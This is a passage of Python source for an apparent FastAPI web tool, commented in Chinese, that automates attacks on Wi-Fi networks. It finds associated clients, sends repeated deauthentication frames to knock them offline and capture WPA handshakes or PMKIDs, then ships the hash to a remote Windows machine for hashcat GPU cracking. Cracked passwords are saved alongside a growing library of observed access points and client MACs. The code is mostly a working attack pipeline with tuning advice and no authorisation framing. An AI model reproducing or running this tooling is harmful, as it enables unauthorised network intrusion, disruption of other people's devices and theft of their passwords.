        f"关联客户端 {diag['station_count']}，PMKID {diag['pmkid']} 条，"
        f"可用 hc22000 哈希 {diag['hash_total']} 条。"
    )

    if diag["packets"] == 0:
        reasons.append("抓包文件里 0 个 802.11 帧：monitor 接口不在目标频道、接口未 up，或 airodump 没真正启动。")

    if diag["eapol_total"] == 0:
        if diag["station_count"] == 0:
            reasons.append("目标 AP 当前 0 个关联客户端：deauth 没有可踢对象，AP 不会自己发起 4 次握手，所以抓不到 EAPOL。")
        else:
            reasons.append(f"有 {diag['station_count']} 个关联客户端，但 deauth 后完全没有 EAPOL：客户端没重连，或 deauth 被 PMF/802.11w 忽略。")
        reasons.append("EAPOL 帧 0 个：完全没有 4 次握手流量。")
        missing.append("M1 + M2（同一 AP/客户端，至少 2 帧）：现在 0 帧")
        missing.append("或 M1 携带的 PMKID：现在 0 条")
    else:
        if diag["eapol_from_ap"] > 0 and diag["eapol_from_sta"] == 0:
            reasons.append(
                f"只抓到 AP 发出的 {diag['eapol_from_ap']} 帧 M1/M3，没有客户端回传的 M2/M4："
                "客户端没有被踢下线重连（或使用了 PMF 忽略 deauth），握手无法配对。"
            )
            missing.append("客户端→AP 的 M2/M4：0 帧（需要它回连才会产生）")
        elif diag["eapol_from_ap"] == 0 and diag["eapol_from_sta"] > 0:
            reasons.append("只看到客户端回传的 M2/M4，没有 AP 发出的 M1/M3：抓包可能漏了握手开头。")
            missing.append("AP→客户端方向的 M1/M3：0 帧")
        if diag["eapol_total"] < 2:
            missing.append(f"握手帧不完整：只有 {diag['eapol_total']} 帧，至少需要 M1+M2 两帧")

    if diag["pmkid"] == 0 and diag["eapol_total"] > 0:
        missing.append("PMKID：0 条（M1 里没带 PMKID，或根本没抓到 M1）")
    if diag["hash_total"] == 0:
        missing.append("可用的 hc22000 哈希：0 条")

    advice = [
        "确认目标 AP 下至少有 1 台真实设备在线（手机/电视/摄像头），没有客户端就无法产生 4 次握手。",
        "把 deauth 轮数调到 5~8、每轮 15~20 帧，并延长等待到 25 秒，给客户端重连留时间。",
        "确认抓包频道与目标 AP 实际频道一致（2.4G/5G 同名 AP 的 BSSID 不同）。",
        "若客户端支持 PMF/802.11w，deauth 会被忽略；这种 AP 只能等自然重连或用 PMKID 主动抓取。",
    ]

    if diag["hc_notes"]:
        missing.append("hcxpcapngtool 判定：" + "；".join(diag["hc_notes"][:3]))

    return {
        "error": reasons[0] if reasons else summary,
        "reasons": reasons,
        "missing": missing,
        "advice": advice,
        "summary": summary,
        "diagnosis": diag,
    }


def run_attack(bssid: str, channel: int, essid: str, params: Optional[dict] = None):
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": bssid, "channel": channel, "essid": essid}}

    client_mac = None
    try:
        config = load_config()
        # 攻击必须独占 monitor：后台连续扫描的 airodump 会和攻击抓包抢频道
        log_attack("停止后台扫描，独占 monitor 接口...")
        stop_background_scan()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在，请先用启动向导创建")

        # 先把 monitor 固定到目标频道，减少切频道丢包
        subprocess.run(["sudo", "iw", "dev", mon, "set", "channel", str(channel)],
                       capture_output=True, timeout=15)

        # ---- 阶段1: 找关联客户端（优先复用刚才扫描结果，省 15 秒） ----
        with state_lock:
            attack_state["status"] = "scanning_clients"
        log_attack(f"目标: {essid} ({bssid}) 频道 {channel}")

        station_macs = []
        cache_age = time.time() - (scan_state.get("started_at") or 0)
        with state_lock:
            if cache_age <= 120:
                for ap in (scan_state.get("aps") or []):
                    if (ap.get("bssid") or "").lower() == bssid.lower():
                        station_macs = [c.get("mac") for c in (ap.get("clients") or []) if c.get("mac")]
                        break
        if station_macs:
            log_attack(f"复用 {int(cache_age)} 秒前的扫描结果，发现 {len(station_macs)} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("扫描目标频道，寻找关联客户端（15 秒）...")
            tmp_prefix = "/tmp/wifi_attack_scan"
            subprocess.run(["sudo", "rm", "-f", f"{tmp_prefix}-01.csv"], capture_output=True)
            proc = subprocess.Popen(
                ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
                 "--output-format", "csv", "-w", tmp_prefix],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            time.sleep(15)
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
            time.sleep(2)

            csv_file = f"{tmp_prefix}-01.csv"
            if os.path.exists(csv_file):
                result = subprocess.run(["sudo", "cat", csv_file], capture_output=True, text=True)
                lines = result.stdout.strip().split("\n")
                in_station = False
                for line in lines:
                    if line.startswith("Station MAC,"):
                        in_station = True
                        continue
                    if in_station and line.strip():
                        parts = [x.strip() for x in line.split(",")]
                        if len(parts) >= 6 and parts[0] and parts[5].upper() == bssid.upper():
                            station_macs.append(parts[0])

        # 排除本机自己的 WiFi MAC（wlan0 就是上网/SSH 链路，不能拿它做 deauth 目标）
        own_macs = local_wifi_macs(mon)
        skipped = [m for m in station_macs if m.lower() in own_macs]
        if skipped:
            station_macs = [m for m in station_macs if m.lower() not in own_macs]
            log_attack(f"跳过本机 MAC（保护 SSH/上网链路）: {', '.join(skipped[:3])}")

        station_count = len(station_macs)
        if station_macs:
            client_mac = station_macs[0]
            log_attack(f"找到 {station_count} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("未找到关联客户端，将使用广播 deauth（效果可能较差）")

        # ---- 阶段2: 抓包 + 多轮 deauth ----
        with state_lock:
            attack_state["status"] = "capturing"
        log_attack("启动抓包...")

        cap_prefix = "/tmp/wifi_attack_cap"
        flag_file = "/tmp/wifi_attack_hs.flag"
        subprocess.run(["sudo", "rm", "-f", f"{cap_prefix}-01.cap", flag_file], capture_output=True)

        proc = subprocess.Popen(
            ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
             "-w", cap_prefix, "--output-format", "cap"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            preexec_fn=os.setsid, bufsize=1,
        )
        threading.Thread(target=_watch_airodump, args=(proc.stdout, flag_file), daemon=True).start()
        time.sleep(5)

        rounds = int(config.get("deauth_rounds", 3))
        frames = int(config.get("deauth_frames", 10))
        wait_time = int(config.get("deauth_wait", 18))

        got_handshake = False
        for r in range(1, rounds + 1):
            with state_lock:
                attack_state["status"] = f"deauth_round_{r}"
            log_attack(f"第 {r}/{rounds} 轮 deauth（{frames} 帧）...")

            if client_mac:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames),
                     "-a", bssid, "-c", client_mac, mon],
                    capture_output=True, timeout=30,
                )
            else:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames), "-a", bssid, mon],
                    capture_output=True, timeout=30,
                )

            log_attack(f"等待客户端重连（最多 {wait_time} 秒，每 2 秒检查一次握手标志）...")
            cap_file = f"{cap_prefix}-01.cap"
            waited = 0
            eapol_count = 0
            while waited < wait_time:
                time.sleep(2)
                waited += 2
                # airodump 的输出由看门线程逐行过滤，这里只看标志文件是否存在
                if os.path.exists(flag_file):
                    got_handshake = True
                    log_attack(f"抓到握手（airodump 已标记 WPA handshake，第 {waited} 秒），停止后续 deauth。")
                    break
            if got_handshake:
                break
            # 本轮没抓到，再统计一次帧数用于日志/诊断（每轮只跑一次 tshark）
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            eapol_count = total
            if not client_mac and from_ap > 0:
                peer = eapol_peer(cap_file, bssid)
                if peer:
                    client_mac = peer
                    log_attack(f"从 AP 的 M1 帧里发现客户端 MAC: {client_mac}（下一轮改为精准 deauth）")
            log_attack(f"本轮结束，EAPOL {eapol_count} 帧（AP→STA {from_ap}，STA→AP {from_sta}，尚未形成握手）")

        log_attack("停止抓包...")
        try:
            os.killpg(os.getpgid(proc.pid), 15)
            proc.wait(timeout=5)
        except Exception:
            try:
                os.killpg(os.getpgid(proc.pid), 9)
            except Exception:
                pass
        time.sleep(2)

        # 最终确认（同样要求双向）
        cap_file = f"{cap_prefix}-01.cap"
        if not got_handshake:
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            if from_ap >= 1 and from_sta >= 1:
                got_handshake = True
            else:
                # 允许仅 M1 提取 PMKID：继续走转换，转换不出来再判定失败
                log_attack(f"未形成双向握手（EAPOL {total} 帧，AP→STA {from_ap}，STA→AP {from_sta}），尝试从 M1 提取 PMKID...")

        # ---- 阶段3: 转换哈希 ----
        with state_lock:
            attack_state["status"] = "converting"
        log_attack("转换为 hc22000 格式...")

        hash_file = "/tmp/wifi_attack_hash.hc22000"
        subprocess.run(["sudo", "rm", "-f", hash_file], capture_output=True)
        subprocess.run(["sudo", "hcxpcapngtool", "-o", hash_file, cap_file],
                       capture_output=True, text=True, timeout=60)

        if not os.path.exists(hash_file) or os.path.getsize(hash_file) == 0:
            diag = analyze_capture(cap_file, bssid, station_count, station_macs)
            fail = build_attack_failure(diag)
            log_attack("哈希转换失败：" + fail["summary"])
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = fail
            return

        hash_size = os.path.getsize(hash_file)
        log_attack(f"哈希文件生成成功，大小 {hash_size} 字节")

        # ---- 归档到资产目录 ----
        import re as _re
        _ts = time.strftime("%Y%m%d_%H%M%S")
        _safe_ssid = _re.sub(r'[^\w\-]', '_', essid)
        _safe_bssid = bssid.replace(":", "")
        _asset_cap = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.cap"
        _asset_hash = ASSETS_DIR / f"{_safe_ssid}_{_safe_bssid}_{_ts}.hc22000"
        subprocess.run(["sudo", "cp", cap_file, str(_asset_cap)], capture_output=True)
        subprocess.run(["sudo", "cp", hash_file, str(_asset_hash)], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", str(_asset_cap), str(_asset_hash)], capture_output=True)
        log_attack(f"已归档到资产目录: {_asset_cap.name}, {_asset_hash.name}")

        # 复制到非sudo可读位置
        subprocess.run(["sudo", "cp", hash_file, "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 阶段4: 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"

        win_host = config.get("windows_host", "").strip()
        win_user = config.get("windows_user", "").strip()
        win_port = str(config.get("windows_port", 22))
        hashcat_path = config.get("hashcat_path", "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}...")

        # 工作目录 = hashcat.exe 上两级（AirWave 目录）
        _hp = hashcat_path.replace("\\", "/")
        work_dir = _hp.rsplit("/", 2)[0]
        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"
        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")

        with state_lock:
            attack_state["status"] = "cracking"

        # 直接前台运行 hashcat（Windows SSH 非交互式会话中后台进程会立刻退出，必须前台运行）
        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 解析结果
        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        # 清理远程临时文件
        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        # ---- 阶段5: 保存结果 ----
        if password:
            log_attack(f"破解成功！密码: {password}")

            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)

            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。可尝试更长掩码或字典攻击。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}


def run_attack_from_asset(filename: str, params: Optional[dict] = None):
    """从资产文件直接发起破解（跳过抓包）"""
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": "", "channel": 0, "essid": ""}}

    try:
        config = load_config()

        # 检查文件存在
        asset_path = ASSETS_DIR / os.path.basename(filename)
        if not asset_path.exists():
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"资产文件不存在: {filename}"}
            return
        if not asset_path.suffix == ".hc22000":
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "只有 .hc22000 哈希文件可以直接破解，.cap 文件需要先转换"}
            return

        # 从文件名解析 essid 和 bssid
        m = re.match(r"^(.+)_([0-9A-Fa-f]{12})_(\d{8}_\d{6})\.hc22000$", asset_path.name)
        if m:
            essid = m.group(1).replace("_", " ")
            bssid = ":".join([m.group(2)[i:i+2] for i in range(0, 12, 2)])
        else:
            essid = asset_path.stem
            bssid = "unknown"
        channel = 0
        client_mac = ""

        log_attack(f"从资产破解: {essid} ({bssid})")
        log_attack(f"资产文件: {asset_path.name} ({asset_path.stat().st_size} 字节)")

        # 复制到 /tmp
        subprocess.run(["cp", str(asset_path), "/tmp/wifi_hash_copy.hc22000"], capture_output=True)
        subprocess.run(["chmod", "644", "/tmp/wifi_hash_copy.hc22000"], capture_output=True)

        # ---- 上传 Windows + Hashcat 破解 ----
        with state_lock:
            attack_state["status"] = "uploading"
            attack_state["target"] = {"bssid": bssid, "channel": channel, "essid": essid}

        win_host = config.get("windows_host", "").strip()
        win_user = config.get("windows_user", "").strip()
        win_port = str(config.get("windows_port", 22))
        hashcat_path = config.get("hashcat_path", "")
        mask = config.get("hashcat_mask", "?d?d?d?d?d?d?d?d")
        mode = config.get("hashcat_mode", "22000")

        if not win_host or not win_user:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": "未配置 Windows 计算节点。请在「配置」页面填写 Windows IP 和用户名。"}
            return

        log_attack(f"上传哈希到 {win_user}@{win_host}...")

        _hp = hashcat_path.replace("\\", "/")
        hashcat_dir = _hp.rsplit("/", 1)[0]
        hashcat_exe = _hp.rsplit("/", 1)[-1]
        remote_hash = f"{hashcat_dir}/wifi_attack_hash.hc22000"
        remote_hash_rel = ".\\wifi_attack_hash.hc22000"

        r = subprocess.run(
            scp_cmd(config) + ["/tmp/wifi_hash_copy.hc22000", f"{win_user}@{win_host}:{remote_hash}"],
            capture_output=True, text=True, timeout=30,
        )
        if r.returncode != 0:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": f"SCP 上传失败: {r.stderr.strip()[:200]}"}
            return

        log_attack("上传成功，启动 Hashcat...")
        with state_lock:
            attack_state["status"] = "cracking"

        try:
            hashcat_cmd = build_hashcat_ps(config, remote_hash_rel, params)
        except ValueError as ve:
            with state_lock:
                attack_state["status"] = "failed"
                attack_state["result"] = {"error": str(ve)}
            return
        mode_txt = {"mask": "掩码暴力", "dict": "字典攻击", "hybrid6": "字典+掩码", "hybrid7": "掩码+字典"}.get(params.get("mode", "mask"), "掩码暴力")
        log_attack(f"Hashcat 运行中（{mode_txt}，GPU 加速）...")
        output = run_hashcat_stream(config, hashcat_cmd, timeout=3600)
        if output.endswith("TIMEOUT"):
            log_attack("Hashcat 运行超时（3600秒）")
            with state_lock:
                attack_state["status"] = "error"
                attack_state["result"] = {"error": "Hashcat 运行超时（3600秒），可缩小掩码空间或用字典"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        password = None
        if "Cracked" in output:
            for line in output.split("\n"):
                line = line.strip()
                if essid in line and ":" in line:
                    parts = line.split(":")
                    if len(parts) >= 5:
                        password = parts[-1].strip()
                        break
            if not password:
                for line in output.split("\n"):
                    line = line.strip()
                    if line.startswith("WPA*") or (bssid.replace(":", "").lower() in line.lower() and ":" in line):
                        parts = line.split(":")
                        if len(parts) >= 5:
                            password = parts[-1].strip()
                            break
        elif "Exhausted" in output:
            log_attack("掩码未命中，未找到密码")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {"error": "掩码未命中。请尝试更大的掩码空间或使用字典。"}
            try:
                subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
            except Exception:
                pass
            return

        try:
            subprocess.run(ssh_cmd(config) + [f'del "{remote_hash}" 2>nul'], capture_output=True, timeout=10)
        except Exception:
            pass

        if password:
            log_attack(f"破解成功！密码: {password}")
            known = load_known()
            known = [k for k in known if k["bssid"].lower() != bssid.lower()]
            known.append({
                "essid": essid,
                "bssid": bssid,
                "channel": channel,
                "password": password,
                "client": client_mac or "",
                "cracked_at": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            save_known(known)
            with state_lock:
                attack_state["status"] = "success"
                attack_state["result"] = {"essid": essid, "bssid": bssid, "password": password}
        else:
            log_attack("未破解（掩码空间已耗尽或超时）。")
            with state_lock:
                attack_state["status"] = "exhausted"
                attack_state["result"] = {
                    "error": "掩码未命中。建议增加掩码长度、使用字典攻击，或确认密码复杂度。",
                    "reasons": [
                        "握手已成功取得，Hashcat 也跑完了，只是候选空间里没有真实密码。",
                        "失败点不在抓包，而在掩码/字典覆盖范围：目标密码长度、字符集或特殊字符超出当前设置。",
                    ],
                    "missing": [
                        f"当前模式: {params.get('mode', 'mask')}，掩码: {params.get('mask') or '(未设置)'}，字典: {params.get('wordlist') or '(未选择)'}",
                        "需要包含真实密码的候选空间（更长掩码、更全字典）",
                    ],
                    "advice": [
                        "先用 weakpass_2_wifi 系列字典跑一遍，再按结果长度做定向掩码。",
                        "掩码长度每加 1 位，空间扩大 10 倍（?d），注意估算耗时。",
                        "确认目标密码是否含大小写混合或符号，纯数字掩码打不到。",
                    ],
                }

    except Exception as e:
        log_attack(f"发生错误: {str(e)}")
        with state_lock:
            attack_state["status"] = "error"
            attack_state["result"] = {"error": str(e)[:300]}



# ============================================================
# FastAPI 路由
# ============================================================
app = FastAPI(title="WiFi Tool")


@app.middleware("http")
async def _no_store_api(request, call_next):
    """API 一律不缓存，避免浏览器回放上一轮的旧状态（例如空结果或 done）。"""
    response = await call_next(request)
    if request.url.path.startswith("/api/"):
        response.headers["Cache-Control"] = "no-store, max-age=0"
    return response


class ScanStartModel(BaseModel):
    duration: Optional[int] = None
    continuous: Optional[bool] = None


class ConfigModel(BaseModel):
    windows_host: str = ""
    windows_user: str = ""
    windows_password: str = ""
    windows_port: int = 22
    hashcat_path: str = "C:\\Users\\7950x\\Desktop\\software i like\\AirWave\\hashcat-6.2.6\\hashcat.exe"
    hashcat_mask: str = "?d?d?d?d?d?d?d?d"
    hashcat_mode: str = "22000"
    hashcat_workload: int = 2
    hashcat_device: int = 2
    hashcat_force: bool = True
    wordlist_dir: str = ""
    scan_duration: int = 45
    scan_refresh: int = 2
    scan_continuous: bool = True
    deauth_rounds: int = 3
    deauth_frames: int = 10
    deauth_wait: int = 18


class AttackModel(BaseModel):
    bssid: str
    channel: int
    essid: str
    mode: str = "mask"
    mask: str = ""
    charset: str = ""
    dictionary: str = ""
    workload: int = 2
    device: int = 2
    force: bool = True
    hash_mode: str = "22000"


@app.get("/fonts/{filename}")
async def font_file(filename: str):
    safe_name = Path(filename).name
    fpath = FONTS_DIR / safe_name
    if not fpath.is_file():
        raise HTTPException(status_code=404, detail="font not found")
    media_type = "font/woff2" if safe_name.endswith(".woff2") else "text/plain; charset=utf-8"
    return FileResponse(str(fpath), media_type=media_type,
                        headers={"Cache-Control": "public, max-age=31536000, immutable"})


@app.get("/", response_class=HTMLResponse)
async def index():
    return HTMLResponse(content=HTML_PAGE, headers={"Cache-Control": "no-store, max-age=0"})


@app.get("/api/config")
async def get_config():
    return load_config()


@app.post("/api/config")
async def post_config(cfg: ConfigModel):
    save_config(cfg.dict())
    return {"ok": True}



@app.post("/api/worker/test")
async def test_worker(cfg: ConfigModel):
    """测试 Windows 计算节点连通性和 Hashcat 可用性"""
    results = []
    def add_step(name, ok, detail=""):
        results.append({"name": name, "ok": ok, "detail": detail})
    c = cfg.dict()
    host = c["windows_host"].strip()
    user = c["windows_user"].strip()
    port = str(c.get("windows_port") or 22)
    hashcat_path = c["hashcat_path"].strip()
    if not host:
        add_step("配置检查", False, "Windows IP 未填写")
        return {"ok": False, "results": results}
    if not user:
        add_step("配置检查", False, "Windows 用户名未填写")
        return {"ok": False, "results": results}
    auth_type = "密码认证" if c.get("windows_password", "").strip() else "免密认证"
    add_step("配置检查", True, f"{user}@{host}:{port}（{auth_type}）")
    # SSH 连通性
    try:
        r = subprocess.run(ssh_cmd(c) + ["whoami"], capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("SSH 连接", True, f"登录用户: {r.stdout.strip()}")
        else:
            err = r.stderr.strip()[:200] or "返回码非0"
            add_step("SSH 连接", False, err)
            return {"ok": False, "results": results}
    except subprocess.TimeoutExpired:
        add_step("SSH 连接", False, "连接超时（10秒），请检查 IP、端口、防火墙和密码")
        return {"ok": False, "results": results}
    except Exception as e:
        add_step("SSH 连接", False, str(e)[:200])
        return {"ok": False, "results": results}
    # 系统信息
    try:
        r = subprocess.run(ssh_cmd(c) + [
            "powershell -Command \"[System.Environment]::OSVersion.VersionString; (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB\""],
            capture_output=True, text=True, timeout=15)
        if r.returncode == 0:
            lines = [x.strip() for x in r.stdout.strip().split("\n") if x.strip()]
            info = f"Windows {lines[0]}" if lines else "未知"
            if len(lines) > 1:
                try: info += f"，内存 {float(lines[1]):.1f} GB"
                except Exception: pass
            add_step("系统信息", True, info)
        else:
            add_step("系统信息", True, "（获取失败，不影响使用）")
    except Exception:
        add_step("系统信息", True, "（获取失败，不影响使用）")
    # GPU 检测
    try:
        r = subprocess.run(ssh_cmd(c) + ["nvidia-smi --query-gpu=name,memory.total --format=csv,noheader"],
                           capture_output=True, text=True, timeout=15)
        if r.returncode == 0 and r.stdout.strip():
            add_step("NVIDIA GPU", True, r.stdout.strip().split("\n")[0].strip())
        else:
            add_step("NVIDIA GPU", False, "未检测到 NVIDIA GPU，Hashcat 将无法 GPU 加速")
    except Exception:
        add_step("NVIDIA GPU", False, "检测失败")
    # Hashcat 文件
    if not hashcat_path:
        add_step("Hashcat 路径", False, "未配置 Hashcat 路径")
        return {"ok": False, "results": results}
    _hp = hashcat_path.replace("\\", "/")
    hashcat_dir = _hp.rsplit("/", 1)[0]
    hashcat_exe = _hp.rsplit("/", 1)[-1]
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"if (Test-Path '{hashcat_path}') {{ Write-Output 'EXISTS' }} else {{ Write-Output 'NOT_FOUND' }}\""],
            capture_output=True, text=True, timeout=15)
        if "EXISTS" in r.stdout:
            add_step("Hashcat 文件", True, hashcat_path)
        else:
            add_step("Hashcat 文件", False, f"文件不存在: {hashcat_path}")
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 文件", False, str(e)[:200])
        return {"ok": False, "results": results}
    # Hashcat 版本
    try:
        r = subprocess.run(ssh_cmd(c) + [
            f"powershell -Command \"cd '{hashcat_dir}'; .\\{hashcat_exe} --version\""],
            capture_output=True, text=True, timeout=20)
        version = r.stdout.strip().split("\n")[0].strip() if r.stdout.strip() else ""
        if version:
            add_step("Hashcat 运行", True, f"版本 {version}")
        else:
            add_step("Hashcat 运行", False, (r.stderr.strip() or "执行失败")[:200])
            return {"ok": False, "results": results}
    except Exception as e:
        add_step("Hashcat 运行", False, str(e)[:200])
        return {"ok": False, "results": results}
    all_ok = all(r["ok"] for r in results)
    return {"ok": all_ok, "results": results}
@app.post("/api/scan/start")
async def start_scan(req: Optional[ScanStartModel] = None):
    config = load_config()
    if req is not None and req.continuous is not None:
        continuous = req.continuous
    else:
        continuous = config.get("scan_continuous", False)
    if req is not None and req.duration:
        dur = 0 if continuous else int(req.duration)
    else:
        dur = 0 if continuous else int(config.get("scan_duration", 45))
    # 继续扫描不覆盖已有结果：把当前结果作为新扫描的种子
    with state_lock:
        prev_aps = list(scan_state.get("aps") or []) if continuous else []
        prev_unassoc = list(scan_state.get("unassociated") or []) if continuous else []
    scan_id = new_scan_id()
    t = threading.Thread(target=run_scan,
                         args=(dur, continuous,
                               prev_aps if prev_aps else None,
                               prev_unassoc if prev_unassoc else None,
                               scan_id),
                         daemon=True)
    t.start()
    return {"ok": True, "scan_id": scan_id}


@app.post("/api/scan/stop")
async def stop_scan():
    global scan_stop_flag
    scan_stop_flag = True
    return {"ok": True}


@app.get("/api/library")
async def library_search(q: str = ""):
    """按 BSSID/ESSID 查询永久 WiFi 资源库。"""
    lib = load_library()
    ql = (q or "").strip().lower()
    items = []
    for rec in lib["aps"].values():
        # 支持按 BSSID / SSID / 客户端 MAC 查询
        hay = str(rec.get("bssid", "")) + " " + str(rec.get("essid", ""))
        if ql and ql not in hay.lower():
            client_hit = any(ql in str(mac).lower() for mac in (rec.get("clients") or {}))
            if not client_hit:
                continue
        # 兼容旧库：返回时补齐新字段
        for f, default in (("frequency", 0), ("auth_mode", ""), ("vendor", ""), ("type", "WIFI"),
                           ("best_rssi", None), ("last_rssi", None), ("beacons", 0), ("ivs", 0), ("lan_ip", "")):
            rec.setdefault(f, default)
        if not rec.get("frequency"):
            rec["frequency"] = channel_to_frequency(rec.get("channel", ""))
        if not rec.get("auth_mode"):
            rec["auth_mode"] = build_auth_mode(rec.get("privacy", ""), rec.get("cipher", ""), rec.get("authentication", ""))
        _apply_ap_type(rec, rec.get("updated_at") or "")
        scans = rec.get("scans") or []
        # 旧版/外部导入记录可能只有 scans，没有聚合字段，这里回退计算
        if not rec.get("first_seen") and scans:
            rec["first_seen"] = min((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("last_seen") and scans:
            rec["last_seen"] = max((s.get("at", "") for s in scans if s.get("at")), default="")
        if not rec.get("scan_count"):
            rec["scan_count"] = len(scans)
        if not rec.get("total_scan_seconds"):
            rec["total_scan_seconds"] = sum(int(s.get("duration", 0) or 0) for s in scans)
        item = dict(rec)
        item["client_count"] = len(rec.get("clients") or {})
        items.append(item)
    items.sort(key=lambda x: x.get("last_seen", ""), reverse=True)
    devices = _library_devices_with_fallback(lib)
    unassoc_count = sum(1 for d in devices.values() if isinstance(d, dict) and d.get("association") != "associated")
    return {"ok": True, "count": len(items), "device_count": len(devices),
            "unassociated_count": unassoc_count,
